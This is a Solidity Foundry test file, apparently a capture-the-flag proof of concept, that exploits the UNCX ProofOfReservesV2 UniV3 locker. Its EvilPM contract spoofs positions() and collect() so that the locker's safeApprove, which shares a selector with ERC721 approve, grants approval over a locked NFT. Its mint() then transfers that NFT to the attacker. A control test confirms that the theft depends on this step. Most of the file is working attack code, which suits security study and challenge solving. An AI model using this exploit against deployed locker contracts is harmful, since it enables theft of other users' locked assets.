// SPDX-License-Identifier: MIT
pragma solidity 0.8.19;

import "forge-std/Test.sol";
import "@openzeppelin/contracts/token/ERC721/ERC721.sol";

// Vulnerable target, reproduced VERBATIM and UNMODIFIED from the challenge source.
import "src/UNCX_ProofOfReservesV2_UniV3.sol";
import "src/IUNCX_ProofOfReservesV2_UniV3.sol";
import "src/ICountryList.sol";
import "src/uniswap-updated/INonfungiblePositionManager.sol";

/// @notice Minimal stand-in for the Uniswap V3 NonfungiblePositionManager (a real ERC721).
///         Its approve(address,uint256) selector == ERC20 approve(address,uint256) == 0x095ea7b3.
contract MockUNIV3 is ERC721 {
    constructor() ERC721("MockUniswapV3", "MV3") {}
    function mint(address to, uint256 id) external { _mint(to, id); }
}

/// @notice Returns true for any country code so lock() passes COUNTRY_LIST validation.
contract MockCountryList is ICountryList {
    function countryIsValid(uint16) external pure override returns (bool) { return true; }
}

/// @notice Malicious INonfungiblePositionManager. Every call is made BY the UNCX locker.
///         It spoofs positions()/collect() and steals the locked NFT inside mint().
contract EvilPM {
    ERC721 public immutable uniV3;
    uint256 public immutable victimId;
    address public locker;
    address public attacker;
    bool public doSteal;

    constructor(ERC721 _uniV3, uint256 _victimId, bool _steal) {
        uniV3 = _uniV3;
        victimId = _victimId;
        doSteal = _steal;
    }

    // First call from the locker: safeTransferFrom(from=player, to=locker, id)
    function safeTransferFrom(address from, address to, uint256) external {
        locker = to;
        attacker = from;
    }

    function factory() external view returns (address) { return address(this); }
    function getPool(address, address, uint24) external view returns (address) { return address(this); }
    function feeAmountTickSpacing(uint24) external pure returns (int24) { return 60; }

    // token0 = the NFT manager; tick range NOT full-range -> forces _convertPositionToFullRange()
    function positions(uint256) external view returns (
        uint96, address, address, address, uint24, int24, int24, uint128,
        uint256, uint256, uint128, uint128
    ) {
        return (
            0, address(0), address(uniV3), address(this), uint24(3000),
            int24(0), int24(0), uint128(1000), 0, 0, 0, 0
        );
    }

    function decreaseLiquidity(INonfungiblePositionManager.DecreaseLiquidityParams calldata)
        external pure returns (uint256, uint256) { return (0, 0); }

    // Returns collectedAmount0 = victimId => locker approves evilPM for tokenId == victimId
    function collect(INonfungiblePositionManager.CollectParams calldata)
        external view returns (uint256, uint256) { return (victimId, 0); }

    // Dummy ERC20.approve for token1 == address(this) so the second safeApprove succeeds
    function approve(address, uint256) external pure returns (bool) { return true; }

    // Called immediately AFTER the vulnerable safeApprove; we are approved for victimId now
    function mint(INonfungiblePositionManager.MintParams calldata)
        external returns (uint256, uint128, uint256, uint256)
    {
        if (doSteal) {
            uniV3.transferFrom(locker, attacker, victimId); // <-- THE STEAL
        }
        return (1, uint128(1), type(uint256).max, type(uint256).max); // huge minted -> skip dust refund
    }

    function burn(uint256) external {}
}

contract TokenLockerPoC is Test {
    MockUNIV3 internal uniV3;
    MockCountryList internal countries;
    UNCX_ProofOfReservesV2_UniV3 internal locker;

    address internal constant PLAYER = address(0xBEEF);

    function setUp() public {
        uniV3 = new MockUNIV3();
        countries = new MockCountryList();

        // Deploy the REAL UNCX locker source (constructor runs => DEFAULT fee + ETERNAL_LOCK set)
        locker = new UNCX_ProofOfReservesV2_UniV3(
            ICountryList(address(countries)),
            payable(address(this)),
            payable(address(this)),
            payable(address(this))
        );

        // Victim: the locker holds a "locked" Uniswap V3 position NFT (tokenId 1)
        uniV3.mint(address(locker), 1);
        assertEq(uniV3.balanceOf(address(locker)), 1, "setup: victim NFT not held");
    }

    function _lock(address pm) internal {
        IUNCX_ProofOfReservesV2_UniV3.LockParams memory p;
        p.nftPositionManager = INonfungiblePositionManager(pm);
        p.nft_id = 1;
        p.dustRecipient = PLAYER;
        p.owner = PLAYER;
        p.additionalCollector = PLAYER;
        p.collectAddress = PLAYER;
        p.unlockDate = block.timestamp + 1;
        p.countryCode = 1;
        p.feeName = "DEFAULT";
        p.r = new bytes[](0);
        vm.prank(PLAYER);
        locker.lock(p);
    }

    /// Challenge.isSolved(): UNI_V3.balanceOf(TARGET) == 0  -> the locker no longer owns the NFT.
    function test_Exploit_StealsLockedNFT() public {
        EvilPM evil = new EvilPM(ERC721(address(uniV3)), 1, true);
        _lock(address(evil));

        assertEq(uniV3.balanceOf(address(locker)), 0, "isSolved: locker still owns NFT");
        assertEq(uniV3.ownerOf(1), PLAYER, "attacker did not receive NFT");
    }

    /// CONTROL: same malicious PM but mint() does NOT steal -> the NFT must stay locked.
    /// Proves the drain requires the approve-selector abuse, not merely a spoofed PM.
    function test_Control_NoSteal_NFTStays() public {
        EvilPM evil = new EvilPM(ERC721(address(uniV3)), 1, false);
        _lock(address(evil));

        assertEq(uniV3.balanceOf(address(locker)), 1, "control: NFT should remain locked");
        assertEq(uniV3.ownerOf(1), address(locker), "control: owner should be locker");
    }
}
